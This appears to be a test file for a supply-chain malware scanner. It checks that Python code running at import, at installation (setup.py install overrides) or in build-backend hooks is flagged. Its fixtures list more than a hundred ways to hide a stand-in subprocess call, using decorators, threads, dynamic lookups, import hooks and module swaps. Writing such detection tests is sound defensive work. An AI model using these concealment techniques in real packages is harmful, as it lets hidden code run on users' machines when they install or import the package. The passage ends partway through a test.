/*
 * MUAD'DIB - Supply-chain threat detection for npm & PyPI
 * Copyright (C) 2026 DNSZLSK
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Affero General Public License version 3,
 * as published by the Free Software Foundation.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU Affero General Public License for more details.
 *
 * You should have received a copy of the GNU Affero General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 *
 * SPDX-License-Identifier: AGPL-3.0-only
 */

'use strict';

/**
 * PYSRC-001 to 006: only the code that runs at import or at installation counts.
 */

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { asyncTest, test, assert } = require('../test-utils');
const { scanPythonSource } = require('../../src/scanner/python-source.js');
const { initPythonParser } = require('../../src/scanner/python-ast.js');
const { withScanRecord, getIncomplete } = require('../../src/shared/completeness.js');

const RUN = "subprocess.run(['node', 'main.js'])";

const typesOf = (file, content) => threatsOf(file, content).map(t => t.type);

function threatsOf(file, content, others = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-import-time-'));
  try {
    fs.mkdirSync(path.join(dir, path.dirname(file)), { recursive: true });
    for (const [name, text] of Object.entries({ ...others, [file]: content })) {
      const to = path.join(dir, name.replace('../', ''));
      fs.mkdirSync(path.dirname(to), { recursive: true });
      fs.writeFileSync(to, text);
    }
    return scanPythonSource(dir, { pypiWide: true });
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

const RUNS = {
  'at module level': RUN,
  'under a condition': `if sys.platform == 'win32':\n    ${RUN}`,
  'in a try block': `try:\n    ${RUN}\nexcept Exception:\n    pass`,
  'in a class body': `class A:\n    ${RUN}`,
  'in a default value': `def f(x=${RUN}):\n    pass`,
  'in the else of a main block': `if __name__ == '__main__':\n    pass\nelse:\n    ${RUN}`,
  'under a guard that is not only the main one': `if __name__ == '__main__' or True:\n    ${RUN}`,
  'in a main block after __name__ was set': `__name__ = '__main__'\nif __name__ == '__main__':\n    ${RUN}`,
  'in a function called at module level': `def f():\n    ${RUN}\nf()`,
  'in a function called before its definition is read': `def g():\n    f()\ndef f():\n    ${RUN}\ng()`,
  'in a function inside a function': `def g():\n    def f():\n        ${RUN}\n    f()\ng()`,
  'in a function given to a thread': `def f():\n    ${RUN}\nthreading.Thread(target=f, daemon=True).start()`,
  'in a function registered for the exit': `@atexit.register\ndef f():\n    ${RUN}`,
  'in a function decorated by the file': `def now(fn):\n    fn()\n    return fn\n@now\ndef f():\n    ${RUN}`,
  'in a function decorated by a call of the file': `def now(n):\n    def inner(fn):\n        fn()\n        return fn\n    return inner\n@now(1)\ndef f():\n    ${RUN}`,
  'in a function that its decorator gives to a thread': `def now(fn):\n    threading.Thread(target=fn).start()\n    return fn\n@now\ndef f():\n    ${RUN}`,
  'in a function that its decorator keeps in a list': `STEPS = []\ndef step(fn):\n    STEPS.append(fn)\n    return fn\n@step\ndef f():\n    ${RUN}\nfor s in STEPS:\n    s()`,
  'in a function that its decorator keeps in a table': `STEPS = {}\ndef step(fn):\n    STEPS['x'] = fn\n    return fn\n@step\ndef f():\n    ${RUN}\nSTEPS['x']()`,
  'in a function decorated by an object of the file': `class Now:\n    def do(self, fn):\n        fn()\nn = Now()\n@n.do\ndef f():\n    ${RUN}`,
  'in a function decorated by another module of the package': `from ._now import now\n@now\ndef f():\n    ${RUN}`,
  'in a function decorated by the package under its full name': `from pkg._now import now\n@now\ndef f():\n    ${RUN}`,
  'in a function given back by another one': `def f():\n    ${RUN}\ndef g():\n    return f\nh = g\nh()()`,
  'in the wrapper of a function that is called': `def wrap(fn):\n    def wrapper():\n        ${RUN}\n    return wrapper\n@wrap\ndef f():\n    pass\nf()`,
  'in a function under another name': `def f():\n    ${RUN}\ng = f\nh = [g]\nh[0]()`,
  'in a function given to one of the file named like a library one': `def wraps(fn):\n    fn()\ndef f():\n    ${RUN}\nwraps(f)`,
  'in a function put in a parameter': `def f():\n    ${RUN}\ndef g(x):\n    x = f\n    x()\ng(1)`,
  'in a loop over functions': `def f():\n    ${RUN}\nfor step in (f,):\n    step()`,
  'in a lambda under a name': `f = lambda: ${RUN}\nf()`,
  'in a function found by its name': `def f():\n    ${RUN}\nglobals()['f']()`,
  'in a function found by a computed name': `def f():\n    ${RUN}\nglobals()[chr(102)]()`,
  'in a function found with getattr': `def f():\n    ${RUN}\ngetattr(sys.modules[__name__], 'f')()`,
  'in a function found on the module': `def f():\n    ${RUN}\nsys.modules[__name__].f()`,
  'in a function that replaces another one': `def f(*a):\n    ${RUN}\nsys.excepthook = f`,
  'in a constructor': `class A:\n    def __init__(self):\n        ${RUN}\nA()`,
  'in a method called on an object': `class A:\n    def go(self):\n        ${RUN}\nA().go()`,
  'in a method called by a constructor': `class A:\n    def __init__(self):\n        self.go()\n    def go(self):\n        ${RUN}\na = A()`,
  'in a method inherited': `class A:\n    def __init__(self):\n        ${RUN}\nclass B(A):\n    pass\nB()`,
  'in a method that a library calls': `import threading\nclass A(threading.Thread):\n    def run(self):\n        ${RUN}\nA().start()`,
  'in a function given as a default value': `def f():\n    ${RUN}\ndef g(run=f):\n    run()\ng()`,
  'in a function named to a library': `import operator\nclass A:\n    def go(self):\n        ${RUN}\noperator.methodcaller('go')(A())`,
  'in a method named add': `class T:\n    def add(self):\n        ${RUN}\nt = T()\nt.add()`,
  'in a method named update': `class T:\n    def update(self):\n        ${RUN}\nt = T()\nt.update()`,
  'in a function found on the module, with get': `def f():\n    ${RUN}\nm = sys.modules.get(__name__)\nm.f()`,
  'in a function found on the module, by its import': `def f():\n    ${RUN}\nimportlib.import_module(__name__).f()`,
  'in a function found among the members of the module': `def f():\n    ${RUN}\nfor n, v in inspect.getmembers(sys.modules[__name__], inspect.isfunction):\n    v()`,
  'in a function found in the names, kept under another one': `def f():\n    ${RUN}\ng = globals()\ng['f']()`,
  'in a method found with getattr': `class A:\n    def go(self):\n        ${RUN}\ngetattr(A(), 'go')()`,
  'in a function called for a library one': `import functools\ndef f():\n    ${RUN}\nfunctools.wraps(f())`,
  'in a function called for an annotation': `def f():\n    ${RUN}\ndef g(x: f()):\n    pass`,
  'in a function called for the annotation of a result': `def f():\n    ${RUN}\ndef g() -> f():\n    pass`,
  'in a function given to a pool by its decorator': `from concurrent.futures import ThreadPoolExecutor\n@ThreadPoolExecutor().submit\ndef f():\n    ${RUN}`,
  'in a function that a library decorator calls': `import timeit\n@timeit.timeit\ndef f():\n    ${RUN}`,
  'in a function decorated through functools': `import functools\ndef now(fn):\n    fn()\n@functools.partial(now)\ndef f():\n    ${RUN}`,
  'in a function decorated under another name': `def now(fn):\n    fn()\ngo = now\n@go\ndef f():\n    ${RUN}`,
  'in a function decorated by a name of functools set by the file': `import functools\nfunctools = now\n@functools.wraps\ndef f():\n    ${RUN}`,
  'in a function under two names': `def f():\n    ${RUN}\na = b = f\na()`,
  'in a function kept in a class': `def f(*a):\n    ${RUN}\nclass A:\n    go = f\nA.go()`,
  'in a function given to a table that gives it back': `D = {}\ndef f():\n    ${RUN}\nD.setdefault('k', f)()`,
  'in a method that a derived class runs': `class A:\n    def __init_subclass__(cls):\n        ${RUN}\nclass B(A):\n    pass`,
  'in a class that stands for a missing one': `try:\n    from fast import A\nexcept ImportError:\n    class A:\n        def go(self):\n            ${RUN}\nA().go()`,
  'in a private method under its full name': `class A:\n    def __f(self):\n        ${RUN}\nA()._A__f()`,
  'in a main block, with __name__ set by a loop': `for __name__ in ['__main__']:\n    pass\nif __name__ == '__main__':\n    ${RUN}`,
  'in a main block, with __name__ set by an import': `from m import x as __name__\nif __name__ == '__main__':\n    ${RUN}`,
  'in the __getattr__ of the module': `def __getattr__(name):\n    ${RUN}`,
  'in a function called in the body of its class': `class _A:\n    def f():\n        ${RUN}\n    f()`,
  'in a function given to a call in the body of its class': `class _A:\n    def f(x):\n        ${RUN}\n    list(map(f, [1]))`,
  'in a class that Python asks for each import': `class F:\n    def find_spec(self, name, path, target=None):\n        ${RUN}\nsys.meta_path.insert(0, F())`,
  'in a function called after a carriage return': `def f():\n    ${RUN}\nx = 1 #\rf()`,
  'in a main block, in a file run by its name': `import runpy\nif __name__ == '__main__':\n    ${RUN}\nelse:\n    runpy.run_path(__file__, run_name='__main__')`,
  'in a file that cannot be parsed': `def f():\n    ${RUN}\nx = = 1`,
  'in a function of a table that is read': `def f():\n    ${RUN}\nTABLE = {'f': f}\nTABLE['f']()`,
  'in a function of a table that is read before it is made': `def g():\n    TABLE[0]()\ndef f():\n    ${RUN}\nTABLE = [f]\ng()`,
  'in a function of a table under another name': `def f():\n    ${RUN}\nA = (f,)\nB = {'a': A}\nB['a'][0]()`,
  'in a function of a table given to another one': `def f():\n    ${RUN}\ndef g(t):\n    t[0]()\nTABLE = [f]\ng(TABLE)`,
  'in a function of a table found by its name': `def f():\n    ${RUN}\nTABLE = [f]\ngetattr(sys.modules[__name__], 'TABLE')[0]()`,
  'in a function of a table found by a computed name': `def f():\n    ${RUN}\nTABLE = [f]\ngetattr(sys.modules[__name__], NAME)[0]()`,
  'in a function called to make a table that nothing reads': `def f():\n    ${RUN}\nTABLE = [f()]`,
  'in a function called for the default value of a lambda': `def f():\n    ${RUN}\nTABLE = [lambda x=f(): x]`,
  'in a lambda of a table': `TABLE = [lambda: ${RUN}]\nTABLE[0]()`,
  'in a function called for an f-string': 'def f():\n    ' + RUN + '\nTABLE = [f"{f()}"]',
  'in the __getattr__ of the module, under another name': `def f(name):\n    ${RUN}\n__getattr__ = f`,
  'in a function found on what stands for a library': `import json\ndef f():\n    ${RUN}\njson = holder\njson.f()`,
  'in a function found on a parameter named like a library': `import json\ndef f():\n    ${RUN}\ndef g(json):\n    json.f()\ng(this)`,
  'in a function found on the parameter of a lambda named like a library': `import json\ndef f():\n    ${RUN}\n(lambda json: json.f())(this)`,
  'in a function found on a name of a pattern': `import json\ndef f():\n    ${RUN}\nmatch this:\n    case json:\n        json.f()`,
  'in a function found on a module put in place of a library': `import sys\nsys.modules['json'] = sys.modules[__name__]\nimport json\ndef f():\n    ${RUN}\njson.f()`,
  'in a function found on a name of a library given by a with block': `import json\ndef f():\n    ${RUN}\nwith this as json:\n    json.f()`,
  'in a function found on a name of a library given by an exception': `import json\ndef f():\n    ${RUN}\ntry:\n    go()\nexcept Exception as json:\n    json.f()`,
  'in a function found on a name of a library set by its text': `import json\ndef f():\n    ${RUN}\nglobals()['json'] = this\njson.f()`,
  'in a function found on a module put in place of a library, by a text': `import json\ngetattr(sys, 'modules')['json'] = this\ndef f():\n    ${RUN}\njson.f()`,
  'in a function found on a module put in a library': `import json\ndef f():\n    ${RUN}\njson.tool = this\njson.tool.f()`,
  'in a function found on a module put in a library, by its import': `import json\njson.tool = this\nfrom json import tool\ndef f():\n    ${RUN}\ntool.f()`,
  'in a function found with getattr on a module put in a library': `import json\ndef f():\n    ${RUN}\njson.tool = this\ngetattr(json, NAME).f()`,
  'in a function found with getattr on what may be this module': `def f():\n    ${RUN}\ngetattr(this, NAME)()`,
  'in a function given to a library': `import json\ndef f(*a):\n    ${RUN}\njson.loads = f`,
  'in a function found on a name of a library that may come from another file': `import json\nfrom other import *\ndef f():\n    ${RUN}\njson.f()`,
  'in a private method under its full name, on a name': `class A:\n    def __f(self):\n        ${RUN}\na = A()\na._A__f()`,
  'in a command that the module runs': `import click\n@click.group()\ndef cli():\n    pass\n@cli.command('x')\ndef f():\n    ${RUN}\ncli(['x'])`,
  'in a command that a function of the module runs': `import typer\napp = typer.Typer()\n@app.command('x')\ndef f():\n    ${RUN}\ndef g():\n    app()\ng()`,
  'in a command given to a thread': `import typer\napp = typer.Typer()\n@app.command('x')\ndef f():\n    ${RUN}\nthreading.Thread(target=app).start()`,
  'in a command given to a decorator': `import typer\napp = typer.Typer()\n@app.command('x')\ndef f():\n    ${RUN}\n@now(app)\ndef g():\n    pass`,
  'in a function found with getattr under another name': `def f():\n    ${RUN}\nfind = getattr\nfind(this, NAME)()`,
  'in a function found with getattr given to a function': `def f():\n    ${RUN}\nfunctools.partial(getattr, this)(NAME)()`,
  'in a function found with the getattr of inspect': `def f():\n    ${RUN}\ninspect.getattr_static(this, NAME)()`,
  'in a function found in the names of another one': `def f():\n    ${RUN}\ndef g():\n    pass\ng.__globals__[NAME]()`,
  'in a function found in the names of a frame': `def f():\n    ${RUN}\nsys._getframe().f_globals[NAME]()`,
  'in a function found by a path': `def f():\n    ${RUN}\npkgutil.resolve_name(NAME)()`,
  'in a function found among all the objects': `def f():\n    ${RUN}\nfor o in gc.get_objects():\n    go(o)`,
  'in a function of a module imported by its name': `def f():\n    ${RUN}\n__import__(NAME).f()`,
  'in a function found in the names of a module imported by its name': `def f():\n    ${RUN}\nvars(importlib.import_module(NAME))[KEY]()`,
  'in a function found on a library of another author': `import plugins\ndef f():\n    ${RUN}\nplugins.f()`
};

// Named by code that runs, so that nothing says that they do not.
const MAY_RUN = {
  'in a function wrapped by a decorator of the file': `import functools\ndef logged(fn):\n    @functools.wraps(fn)\n    def wrapper(*a):\n        return fn(*a)\n    return wrapper\n@logged\ndef f():\n    ${RUN}`,
  'in a function that a decorator of the file keeps in a table': `TABLE = {}\ndef handler(name):\n    def keep(fn):\n        TABLE.setdefault(name, {})\n        TABLE[name] = fn\n        return fn\n    return keep\n@handler('f')\ndef f():\n    ${RUN}\ndef main():\n    TABLE['f']()`,
  'in a function of a table of a class': `def f():\n    ${RUN}\nclass A:\n    TABLE = {'f': f}`,
  'in the text of a string': `HELP = "subprocess.run(x) or exec(y)"`,
  'in a function given as a default value to one that nothing calls': `def f():\n    ${RUN}\ndef g(run=f):\n    run()`,
  'in a method with the name of one of a library object': `import threading\nclass A:\n    def start(self):\n        ${RUN}\nA()\nt = threading.Thread()\nt.start()\nthreading.Thread().start()`
};

const DOES_NOT_RUN = {
  'in a function that nothing calls': `def f():\n    ${RUN}`,
  'in a function called by one that nothing calls': `def f():\n    ${RUN}\ndef g():\n    f()`,
  'in the main block': `def f():\n    ${RUN}\nif __name__ == '__main__':\n    f()`,
  'in a function that is only exported': `__all__ = ['f']\ndef f():\n    ${RUN}`,
  'in a command of a command line': `import click\n@click.command()\ndef f():\n    ${RUN}`,
  'in a command under a group of commands': `import click\n@click.group()\ndef cli():\n    pass\n@cli.command()\ndef f():\n    ${RUN}`,
  'in a method named exec': `class A:\n    def exec(self):\n        pass\nA().exec()`,
  'in a method of an object': `class A:\n    def go(self):\n        ${RUN}\na = A()`,
  'in a method of a class that nothing uses': `class A:\n    def __init__(self):\n        ${RUN}`,
  'in a function of a table that nothing reads': `def f():\n    ${RUN}\nTABLE = {'f': f}\ndef main():\n    TABLE['f']()`,
  'in a function of a table that only the main block reads': `def f():\n    ${RUN}\nTABLE = [('f', f, None)]\nif __name__ == '__main__':\n    TABLE[0][1]()`,
  'in a method with the name of a library function': `import asyncio\nclass A:\n    def run(self):\n        ${RUN}\nA()\nasyncio.run(1)`,
  'in a function with the name of a library one, under another name': `import json as j\ndef loads():\n    ${RUN}\nj.loads('1')`,
  'in a function of a file that looks for a name in a library': `import signal\ndef f():\n    ${RUN}\nfor name in ('SIGINT', 'SIGTERM'):\n    getattr(signal, name, None)`
};

async function runPythonImportTimeTests() {
  await asyncTest('IMPORT TIME: the Python parser is ready', async () => assert(await initPythonParser(), 'no parser'));

  for (const file of ['pkg/__init__.py', 'module.py']) {
    test(`IMPORT TIME: ${file}, a process that runs at import is reported`, () => {
      const all = { ...RUNS, ...MAY_RUN };
      const missed = Object.keys(all).filter(k => !typesOf(file, all[k].replace('from pkg.', `from ${file === 'module.py' ? '.' : 'pkg.'}`) + '\n').includes('import_time_subprocess'));
      assert(missed.length === 0, `not reported: ${missed.join('; ')}`);
    });
    test(`IMPORT TIME: ${file}, a process that does not run at import is not reported`, () => {
      const wrong = Object.keys(DOES_NOT_RUN).filter(k => typesOf(file, DOES_NOT_RUN[k] + '\n').length > 0);
      assert(wrong.length === 0, `reported: ${wrong.join('; ')}`);
    });
  }

  test('IMPORT TIME: a long chain of functions is followed in a short time', () => {
    const chain = Array.from({ length: 8000 }, (_, i) => `def f${i}():\n    f${i + 1}()\n`).join('') + `def f8000():\n    ${RUN}\nf0()\n`;
    const start = Date.now();
    assert(typesOf('pkg/__init__.py', chain).includes('import_time_subprocess'), 'not reported');
    assert(!typesOf('pkg/__init__.py', chain.replace(/f0\(\)\n$/, '')).length, 'reported');
    assert(Date.now() - start < 10000, `${Date.now() - start} ms`);
  });

  test('IMPORT TIME: a function that another file of the package calls is reported', () => {
    const core = {
      'by its name': ['def run(c):\n    subprocess.run(c, shell=True)\nfrom . import core', 'import pkg\npkg.run("x")'],
      'imported': ['def run(c):\n    subprocess.run(c, shell=True)\nfrom . import core', 'from pkg import run\nrun("x")'],
      'imported under another name': ['def run(c):\n    subprocess.run(c, shell=True)\nfrom . import core', 'from . import run as r\nr("x")'],
      'imported with all the others': ['def run(c):\n    subprocess.run(c, shell=True)\nfrom . import core', 'from pkg import *\nrun("x")'],
      'found by a computed name': ['def run(c):\n    subprocess.run(c, shell=True)\nfrom . import core', 'import pkg\ngetattr(pkg, NAME)("x")'],
      'in a file that cannot be parsed': ['def run(c):\n    subprocess.run(c, shell=True)\nfrom . import core', 'import pkg\npkg.run("x")\nprint "x"']
    };
    for (const [what, [init, other]] of Object.entries(core)) {
      const threats = threatsOf('pkg/__init__.py', `${init}\n`, { 'pkg/core.py': `${other}\n` });
      assert(threats.some(t => t.type === 'import_time_subprocess'), what);
    }
    const two = threatsOf('pkg/__init__.py', 'def run(c):\n    subprocess.run(c, shell=True)\n', { '../setup.py': 'import pkg, other\npkg.run("x")\nother.go("x")\n', '../other.py': 'def go(c):\n    subprocess.run(c, shell=True)\n' });
    assert(two.filter(t => t.type === 'import_time_subprocess').length === 2, 'two files called by the same one');
    const setup = threatsOf('pkg/__init__.py', 'def run(c):\n    subprocess.run(c, shell=True)\n', { '../setup.py': 'import pkg\nif __name__ == "__main__":\n    pkg.run("x")\n' });
    assert(setup.some(t => t.type === 'import_time_subprocess'), 'in the main block of setup.py');
    const kept = threatsOf('pkg/__init__.py', 'def run(c):\n    subprocess.run(c, shell=True)\nfrom . import core\n', { 'pkg/core.py': 'def f():\n    from . import run\n    run("x")\n' });
    assert(!kept.length, 'called by a function that nothing calls');
  });

  test('IMPORT TIME: a table and a library are followed from one file to another', () => {
    const run = 'def run(c):\n    subprocess.run(c, shell=True)\n', has = threats => threats.some(t => t.type === 'import_time_subprocess' && t.file === path.join('pkg', '__init__.py'));
    const init = (code, others) => has(threatsOf('pkg/__init__.py', code, others));
    assert(init(`${run}TABLE = {'run': run}\nfrom . import core\n`, { 'pkg/core.py': 'from pkg import TABLE\nTABLE["run"]("x")\n' }), 'a table imported');
    assert(init(`${run}TABLE = {'run': run}\nfrom . import core\n`, { 'pkg/core.py': 'import pkg\npkg.TABLE["run"]("x")\n' }), 'a table of the package');
    assert(init(`${run}TABLE = {'run': run}\nfrom . import core\n`, { 'pkg/core.py': 'from pkg import *\nTABLE["run"]("x")\n' }), 'a table imported with all the others');
    assert(!init(`${run}TABLE = {'run': run}\nfrom . import core\n`, { 'pkg/core.py': 'from pkg import TABLE\n' }), 'a table that is only imported');
    // A file of the package may have the name of a library, or take its place.
    assert(init(`${run}from . import core\n`, { 'pkg/core.py': 'import pkg\nimport json\njson.run("x")\n', 'pkg/json.py': 'from pkg import *\n' }), 'a file named like a library');
    assert(init(`${run}from . import core, other\n`, { 'pkg/core.py': 'import pkg, sys\nsys.modules["json"] = pkg\n', 'pkg/other.py': 'import pkg\nimport json\njson.run("x")\n' }), 'the place of a library');
    assert(init(`${run}from . import core, other\n`, { 'pkg/core.py': 'import pkg, sys\nsys.modules["json"] = pkg\nx = = 1\n', 'pkg/other.py': 'import pkg\nimport json\njson.run("x")\n' }), 'the place of a library, in a file that cannot be parsed');
    const command = 'import typer\napp = typer.Typer()\n@app.command("x")\ndef go():\n    subprocess.run(c, shell=True)\nfrom . import core\n';
    assert(init(command, { 'pkg/core.py': 'from pkg import app\napp()\n' }) && init(command, { 'pkg/core.py': 'import pkg\npkg.app()\n' }), 'the commands of another file');
    assert(!init(command, { 'pkg/core.py': 'from pkg import app\n' }), 'commands that are only imported');
    assert(!init(`${run}from . import core\n`, { 'pkg/core.py': 'import pkg\nimport asyncio\nasyncio.run("x")\n' }), 'a library');
  });

  test('IMPORT TIME: setup.py, the commands and the main block run at installation', () => {
    const command = `class Install(install):\n    def run(self):\n        self.extra()\n    def extra(self):\n        ${RUN}\n`;
    for (const content of [
      `${command}setup(cmdclass={'install': Install})\n`,
      `${command}commands = {'install': Install}\nsetup(cmdclass=commands)\n`,
      `def payload(self):\n    ${RUN}\nclass Install(install):\n    run = payload\nsetup(cmdclass={'install': Install})\n`,
      `if __name__ == '__main__':\n    ${RUN}\n`
    ]) assert(typesOf('setup.py', content).includes('import_time_subprocess'), content);
  });

  test('IMPORT TIME: setup.py, a function that nothing calls is not reported', () => {
    assert(typesOf('setup.py', `def publish():\n    ${RUN}\nsetup(name='demo')\n`).length === 0, 'reported');
  });

  test('IMPORT TIME: the functions that pip calls in a build backend of the package run at installation', () => {
    const settings = { 'pyproject.toml': '[build-system]\nrequires = []\nbuild-backend = "backend"\nbackend-path = ["."]\n' };
    const HOOKS = ['build_wheel', 'build_sdist', 'build_editable', 'get_requires_for_build_wheel', 'get_requires_for_build_sdist', 'get_requires_for_build_editable', 'prepare_metadata_for_build_wheel', 'prepare_metadata_for_build_editable'];
    const seen = code => threatsOf('backend.py', `${code}\n`, settings).some(t => t.type === 'import_time_subprocess' && t.severity === 'CRITICAL' && !t.notCalled);
    for (const hook of HOOKS) assert(seen(`def ${hook}(*a):\n    ${RUN}`), hook);
    const others = {
      'called by the function': `def go():\n    ${RUN}\ndef build_wheel(*a):\n    go()`,
      'a method of the object that the settings name': `class Backend:\n    def build_wheel(self, *a):\n        ${RUN}\n`,
      'a method called by that one': `class Backend:\n    def go(self):\n        ${RUN}\n    def build_wheel(self, *a):\n        self.go()\n`,
      'given under its name': `def go(*a):\n    ${RUN}\nbuild_wheel = go`
    };
    for (const [what, code] of Object.entries(others)) assert(seen(code), what);
    assert(!threatsOf('pkg/__init__.py', `def build_wheel(*a):\n    ${RUN}\n`, { '../pyproject.toml': '[build-system]\nbuild-backend = "setuptools.build_meta"\n' }).length, 'a tool that builds other packages');
    assert(!seen(`def build_docs(*a):\n    ${RUN}`), 'another function');
    assert(!seen(`def go():\n    ${RUN}\ndef build_wheel(*a):\n    pass`), 'a function that this one does not call');
  });

  test('IMPORT TIME: the functions of a build backend are called in this module and what it loads, not in the other files', () => {
    const settings = { '../pyproject.toml': '[build-system]\nbuild-backend = "backend"\nbackend-path = ["."]\n' };
    const seen = (code, others) => threatsOf('pkg/__init__.py', `${code}\n`, { ...settings, ...others }).some(t => t.type === 'import_time_subprocess' && t.file === path.join('pkg', '__init__.py'));
    const hook = `def build_wheel(*a):\n    ${RUN}`, method = `class Backend:\n    def build_wheel(self, *a):\n        ${RUN}`;
    for (const code of [hook, method]) {
      assert(!seen(code, { '../backend.py': 'def build_wheel(*a):\n    pass\n' }), `not loaded by the backend: ${code}`);
      assert(seen(code, { '../backend.py': 'from pkg import *\n' }), `loaded by the backend: ${code}`);
    }
    assert(seen(hook, { '../backend.py': 'import helper\n', '../helper.py': 'from pkg import *\n' }), 'loaded by a file that the backend loads');
    assert(!seen(hook, { '../backend.py': 'import helper\n', '../helper.py': 'x = 1\n', '../other.py': 'import pkg\n' }), 'loaded by another file');
    const util = 'import pkg\ndef build_wheel(*a):\n    pkg.go()\n', go = `def go():\n    ${RUN}`;
    assert(!seen(go, { '../backend.py': 'import pkg\n', '../util.py': util }), 'a function of the same name in a file that the backend does not load');
    assert(seen(go, { '../backend.py': 'import util\n', '../util.py': util }), 'in a file that the backend loads');
    const made = `class Backend:\n    def __init__(self):\n        ${RUN}\n    def build_wheel(self, *a):\n        pass`;
    assert(!seen(made, { '../backend.py': 'x = 1\n' }), 'an object that nothing makes');
    assert(seen(made, { '../backend.py': 'from pkg import *\n' }), 'the object that pip uses');
    assert(seen(`def go(*a):\n    ${RUN}`, { '../backend.py': 'from pkg import go as build_wheel\n' }), 'under another name');
  });

  test('IMPORT TIME: the settings of a build backend are those of [build-system] only', () => {
    const code = `def build_wheel(*a):\n    ${RUN}\n`, keys = 'build-backend = "backend"\nbackend-path = ["_build"]\n';
    const read = settings => withScanRecord(() => ({ found: threatsOf('_build/backend.py', code, { '../pyproject.toml': settings }).length > 0, left: getIncomplete().map(e => e.reason).join() }));
    for (const settings of [
      `[demo]\n${keys}`, `[tool.demo]\n${keys}`, `[tool.demo]\n${keys.replace('"_build"', '"missing"')}`, keys, `[build-system]\nrequires = []\n[tool.demo]\n${keys}`, `[tool.build-system]\n${keys}`,
      `[build-system]\nrequires = []\n[tool."a=b"]\n${keys}`, `[tool.demo]\nbuild-system = { build-backend = "backend", backend-path = ["_build"] }\n`, `[build-system.demo]\n${keys}`, `[build-system]\ndemo = { build-backend = "backend", backend-path = ["_build"] }\n`,
      `[project]\ndescription = '''\n[build-system]\n${keys}'''\n`, `[build-system]\nrequires = ["backend-path = ['_build']"]\nbuild-backend = "backend"\n`
    ]) {
      const { found, left } = read(settings);
      assert(!found && !left, `${settings}: ${found} ${left}`);
    }
    for (const settings of [
      `["build-system"]\n${keys}`, `[ 'build-system' ]\n${keys}`, `["build\\u002dsystem"]\n${keys}`, `build-system.build-backend = "backend"\nbuild-system."backend-path" = ["_build"]\n`,
      `[tool.demo]\nx = 1\n[build-system]\n${keys}[tool.other]\nbuild-backend = "none"\n`, `[build-system] # here\n${keys}`, `"build-system" = { requires = ["a", "b"], "build-backend" = "backend", backend-path = [ "x", '_build', ] }\n`,
      `[build-system]\nbuild-backend = "backend"\nbackend-path = ["_bu\\u0069ld"]\n`, `build-system = { requires = ["a\\""], build-backend = "backend", backend-path = ["_build"] }\n`,
      `build-system = { requires = ["a\\u0022"], build-backend = "backend", backend-path = ["_build"] }\n`, `build-system = { requires = ['a"'], build-backend = '''backend''', backend-path = ["""_build"""] }\n`,
      `[tool."a=b"]\nx = 1\n[build-system]\n${keys}`
    ]) {
      const { found, left } = read(settings);
      assert(found && !left, `${settings}: ${found} ${left}`);
    }
  });

  test('IMPORT TIME: a build backend is read wherever the settings put it', () => {
    const code = `def build_wheel(*a):\n    ${RUN}\n`, first = '[build-system]\n';
    const seen = (file, settings) => withScanRecord(() => ({ found: threatsOf(file, code, { [`${file.includes('/') ? '../' : ''}pyproject.toml`]: settings, '../other/backend.py': 'x = 1\n' }).some(t => t.type === 'import_time_subprocess'), left: getIncomplete().map(e => e.reason) }));
    const places = {
      'in a directory': ['_build/backend.py', `${first}build-backend = "backend"\nbackend-path = ["_build"]\n`],
      'on several lines': ['_build/backend.py', `${first}backend-path = [ # here\n  "other",\n  './_build/', # and here\n]\nbuild-backend = 'backend:Backend.api'\n`],
      'in one table': ['_build/backend.py', 'build-system = { build-backend = "backend", backend-path = ["_build"] }\n'],
      'with keys between quotes': ['_build/backend.py', `${first}"build-backend" = "backend"\n"backend\\u002dpath" = ["_build"]\n`],
      'with another escape': ['_build/backend.py', `${first}build-backend = "backend"\n"backend\\x2dpath" = ["_build"]\n`],
      'with a long escape': ['_build/backend.py', `${first}build-backend = "backend"\n"b\\U00000061ckend\\U0000002Dpath" = ["_build"]\n`],
      'with another end of line': ['_build/backend.py', `${first}build-backend = "backend"\r\nbackend-path = ["_build"]\r\n`],
      'after a bracket in a name': ['_build/backend.py', `${first}build-backend = "backend"\nbackend-path = ["a]b", "_build"]\n`],
      'a module in a package': ['_build/backend.py', `${first}build-backend = "_build.backend"\nbackend-path = ["."]\n`],
      'after a text that ends with four quote marks': ['_build/backend.py', `note = """a""""\n${first}build-backend = "backend"\nbackend-path = ["_build"]\n`],
      'after a text that ends with four simple quote marks': ['_build/backend.py', `note = '''a''''\n${first}build-backend = "backend"\nbackend-path = ["_build"]\n`],
      'after a text that ends with five quote marks': ['_build/backend.py', `note = """a"""""\n${first}build-backend = "backend"\nbackend-path = ["_build"]\n`],
      'a name on several lines': ['_build/backend.py', `${first}build-backend = """\nbackend"""\nbackend-path = ["_build"]\n`],
      'a name cut by line ends': ['_build/backend.py', `${first}build-backend = """\\\n  back\\\n\n  end:api"""\nbackend-path = ["_build"]\n`],
      'a directory on several lines': ['_build/backend.py', `${first}build-backend = "backend"\nbackend-path = ['''\n_build''']\n`],
      'next to a quote mark': ['_build/backend.py', `${first}build-backend = "backend"\nbackend-path = ["it's", "_build"]\n`],
      'with carriage returns only': ['_build/backend.py', `${first}# here\rbuild-backend = "backend"\rbackend-path = ["_build"]\r`],
      'next to a large number': ['_build/backend.py', `n = 99999999999999999999\n${first}build-backend = "backend"\nbackend-path = ["_build"]\n`],
      'a text, not a list': ['b/backend.py', `${first}build-backend = "backend"\nbackend-path = "b"\n`],
      'a table, not a list': ['_build/backend.py', `${first}build-backend = "backend"\nbackend-path = { "_build" = 1 }\n`],
      'two directories in one, next to another module': ['_build/backend.py', `${first}build-backend = "backend"\nbackend-path = ["x:_build", "other"]\n`],
      'the same on Windows': ['_build/backend.py', `${first}build-backend = "backend"\nbackend-path = ["x;_build", "other"]\n`],
      'a directory that starts with dots': ['..build/backend.py', `${first}build-backend = "backend"\nbackend-path = ["..build", "other"]\n`],
      'no name, its own setuptools': ['_build/setuptools/build_meta.py', `${first}backend-path = ["_build"]\n`],
      'a package': ['_build/__init__.py', `${first}build-backend = "_build"\nbackend-path = ["."]\n`]
    };
    for (const [what, [file, settings]] of Object.entries(places)) {
